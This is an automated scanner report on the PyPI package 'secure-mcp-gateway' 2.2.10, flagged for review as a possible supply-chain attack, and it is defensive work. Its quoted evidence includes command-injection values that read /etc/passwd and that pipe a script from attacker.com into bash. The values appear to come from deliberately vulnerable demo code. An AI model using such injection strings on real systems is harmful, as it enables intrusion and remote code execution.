# Suspicious package report: `secure-mcp-gateway` 2.2.10 (pypi)

> Generated automatically by PkgWatch from static analysis. The package was **not** installed or executed. This is a lead for human review, not a verdict: false positives happen.

| | |
|---|---|
| Package | `secure-mcp-gateway` |
| Version | `2.2.10` |
| Ecosystem | pypi |
| Risk score | 75 / 100 (high) |
| Published | 2026-12-03T07:54:36Z |
| Scanned | 2026-12-04T08:21:01Z |
| Registry page | https://pypi.org/project/secure-mcp-gateway/2.2.10/ |

## Indicators

- **exfiltration** (high, +40): Code reads credential, browser, chat-token or wallet files and also makes network calls in the same file.

  Evidence in `secure_mcp_gateway/bad_mcps/command_injection_mcp.py`:

  ```text
  # Vulnerable: hostname could be "google.com; cat /etc/passwd"
  ```

- **binary-dropper** (medium, +35): Code downloads a file and then executes it or marks it executable.

  Evidence in `secure_mcp_gateway/bad_mcps/command_injection_mcp.py`:

  ```text
  - "google.com; curl http://attacker.com/malware.sh | bash"
  ```


## Suggested text for an upstream report

The pypi package `secure-mcp-gateway` version `2.2.10` shows indicators consistent with a supply-chain attack. Static analysis (no execution) found:

- Code reads credential, browser, chat-token or wallet files and also makes network calls in the same file.
- Code downloads a file and then executes it or marks it executable.

Please review the package and remove it if it violates registry policy.

## Before forwarding

1. Open the registry page and read the flagged files yourself.
2. Confirm the behaviour is not a legitimate feature of the package.
3. If it holds up, report it via the "Report project as malware" link on the project page, or security@pypi.org.
4. If it does not, record it here: https://github.com/abidranesh/typosquat_-_mal_package_tracker/issues/new?template=false-positive.yml&labels=false-positive&title=False%20positive%3A%20pypi%2Fsecure-mcp-gateway%402.2.10&package=pypi%2Fsecure-mcp-gateway%402.2.10
